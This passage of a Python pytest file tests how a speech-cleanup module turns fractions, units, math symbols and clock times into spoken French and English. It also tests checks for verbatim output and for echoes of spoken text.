        ("¼", "Un quart.", "One quarter."),
        ("¾", "Trois quarts.", "Three quarters."),
        ("⅛", "Un huitième.", "One eighth."),
        ("⅜", "Trois huitièmes.", "Three eighths."),
        ("⅝", "Cinq huitièmes.", "Five eighths."),
        ("⅞", "Sept huitièmes.", "Seven eighths."),
    ],
)
def test_fractions_and_mixed_numbers_are_spoken(raw, fr, en):
    assert prepare_speech(raw, language="fr")[0] == fr
    assert prepare_speech(raw, language="en")[0] == en


@pytest.mark.parametrize(
    ("language", "raw", "spoken"),
    [
        ("fr", "Étape 1/2", "Étape 1 sur 2."),
        ("fr", "page 1/2", "page 1 sur 2."),
        ("fr", "partie 1/2", "partie 1 sur 2."),
        ("en", "step 1/2", "step 1 of 2."),
        ("en", "page 7/12", "page 7 of 12."),
        ("en", "part 3/4", "part 3 of 4."),
        ("fr", "étape ⅓", "étape 1 sur 3."),
        ("fr", "La part est 2/3.", "La part est deux tiers."),
        ("en", "The value is 1/2.", "The value is one half."),
        ("fr", "Ajoutez 3/4 de tasse.", "Ajoutez trois quarts de tasse."),
        ("en", "Add 3/4 of a cup.", "Add three quarters of a cup."),
    ],
)
def test_fractions_follow_context_and_stay_lowercase_in_the_middle(language, raw, spoken):
    assert prepare_speech(raw, language=language)[0] == spoken


def test_fractions_capitalize_after_a_sentence_period_and_leave_other_tokens():
    assert prepare_speech("3 × 4 = 12. 1/2. H4A 2L1.", language="fr")[0] == "3 fois 4 = 12. Un demi. H4A 2L1."
    assert prepare_speech("3 × 4 = 12. 1/2. H4A 2L1.", language="en")[0] == "3 times 4 = 12. One half. H4A 2L1."


@pytest.mark.parametrize("raw", ["24/7", "31/12/2026", "5/2", "src/1/2", "v1/2"])
def test_fractions_leave_other_slash_tokens_alone(raw):
    assert prepare_speech(raw, language="fr")[0] == raw + "."
    assert prepare_speech(raw, language="en")[0] == raw + "."


def test_fractions_are_verbatim_and_missing_word_is_false():
    raw = "1/2."
    spoken = prepare_speech(raw, language="fr")[0]
    assert spoken == "Un demi."
    assert is_verbatim(raw, spoken, "fr") is True
    assert is_verbatim(raw, "Un.", "fr") is False
    assert is_verbatim("1/2", "Un demi", "fr") is True


def test_inserted_phrases_are_capitalized_at_sentence_start():
    assert (
        prepare_speech("3 × 4. Environ ≈ 10. ± 2. 5 m².", language="fr")[0]
        == "3 fois 4. Environ 10. Plus ou moins 2. 5 mètres carrés."
    )
    assert (
        prepare_speech("30 s. (850 − 100) ÷ 110.", language="fr")[0]
        == "30 secondes. Entre parenthèses, 850 moins 100, divisé par 110."
    )
    assert (
        prepare_speech("3 × 4. ≈ 10. ± 2. 5 m².", language="en")[0]
        == "3 times 4. About 10. Plus or minus 2. 5 square meters."
    )
    assert (
        prepare_speech("30 s. (850 - 100) ÷ 110.", language="en")[0]
        == "30 seconds. In parentheses, 850 minus 100, divided by 110."
    )


def test_inserted_phrases_in_the_middle_of_a_sentence_stay_lowercase():
    assert (
        prepare_speech(
            "Le calcul 3 × 4. Une valeur de ± 2. Le résultat est ≈ 10. Le total (850 − 100) ÷ 110.",
            language="fr",
        )[0]
        == "Le calcul 3 fois 4. Une valeur de plus ou moins 2. Le résultat est environ 10. "
        "Le total entre parenthèses, 850 moins 100, divisé par 110."
    )
    assert (
        prepare_speech(
            "The sum 3 × 4. A value of ± 2. The result is ≈ 10. The total (850 − 100) ÷ 110.",
            language="en",
        )[0]
        == "The sum 3 times 4. A value of plus or minus 2. The result is about 10. "
        "The total in parentheses, 850 minus 100, divided by 110."
    )


def test_capitalized_inserted_phrase_is_verbatim_and_missing_word_is_false():
    raw = "± 2."
    spoken = prepare_speech(raw, language="fr")[0]
    assert spoken == "Plus ou moins 2."
    assert is_verbatim(raw, spoken, "fr") is True
    assert is_verbatim(raw, "Plus ou moins.", "fr") is False


def test_speak_units_accepts_nbsp_and_narrow_nbsp():
    from daemon.speech_cleanup import speak_units

    assert speak_units("20\u00a0°C", "fr") == "20 degrés Celsius"
    assert speak_units("50\u202fkm/h", "en") == "50 kilometers per hour"


@pytest.mark.parametrize(
    ("language", "raw"),
    [
        ("fr", "Il fait −8 °C."),
        ("en", "It is 68 °F."),
        ("fr", "Roule à 50 km/h."),
        ("en", "Ride at 1 km/h."),
        ("fr", "Attends 30 s."),
        ("fr", "La surface est 5 m²."),
        ("fr", "La valeur est ± 2."),
        ("fr", "Calcule 550 ÷ 110."),
    ],
)
def test_units_and_symbols_are_verbatim(language, raw):
    spoken = prepare_speech(raw, language=language)[0]
    assert is_verbatim(raw, spoken, language) is True


def test_unit_speech_is_not_verbatim_when_a_word_is_missing():
    raw = "Il fait −8 °C."
    spoken = prepare_speech(raw, language="fr")[0]
    assert is_verbatim(raw, spoken.replace("Celsius", ""), "fr") is False
    raw_en = "Ride at 50 km/h."
    spoken_en = prepare_speech(raw_en, language="en")[0]
    assert is_verbatim(raw_en, spoken_en.replace("per hour", ""), "en") is False


@pytest.mark.parametrize(
    ("written", "spoken"),
    [
        ("It is now 22:44.", "It is now 22 hours 44."),
        ("It is 09:05.", "It is 9 hours 05."),
        ("It is 22:00.", "It is 22 hours."),
        ("It is 10:44 PM.", "It is 22 hours 44."),
        ("It is 12:05 a.m.", "It is 0 hours 05."),
        ("It is 22 h 44.", "It is 22 hours 44."),
    ],
)
def test_english_speech_spells_clock_times_in_24_hour_words(written, spoken):
    assert prepare_speech(written, language="en")[0] == spoken


@pytest.mark.parametrize("written", ["Il est 22:44.", "Il est 22 h 44."])
def test_french_speech_keeps_its_clock_times(written):
    assert prepare_speech(written, language="fr")[0] == written


@pytest.mark.parametrize("written", ["The aspect ratio is 16:9.", "Version 2:3 is old."])
def test_a_ratio_is_not_a_clock_time(written):
    assert prepare_speech(written, language="en")[0] == written


def test_language_code_takes_the_primary_subtag():
    assert language_code("fr-CA") == "fr"
    assert language_code(" EN_us ") == "en"
    assert language_code("") == ""
    assert language_code(None) == ""


def test_echo_is_the_last_spoken_text_heard_soon_after_playback():
    spoken = "The tests pass and the build is green."
    assert is_echo("The tests pass and the build is green.", spoken, 0.2) is True
    assert is_echo("the tests pass and the bill is green", spoken, 0.2) is True
    assert is_echo("The tests pass and the build is green.", spoken, 1.6) is False
    assert is_echo("The tests pass and the build is green.", spoken, 10.0) is False
    assert is_echo("The tests pass and the build is green.", spoken, None) is False
    assert is_echo("The tests pass and the build is green.", None, 0.2) is False
    assert is_echo("The build is green and the tests pass.", spoken, 0.2) is False
    assert is_echo("The tests pass and the build is green.", spoken, -0.1) is True


@pytest.mark.parametrize("reply", ["Deny", "Oui", "Allow once", "Stop", "Yes", "Non"])
def test_a_short_reply_is_never_echo(reply):
    spoken = "Deny Oui Allow once Stop Yes Non please continue"
    assert is_echo(reply, spoken, 0.1) is False
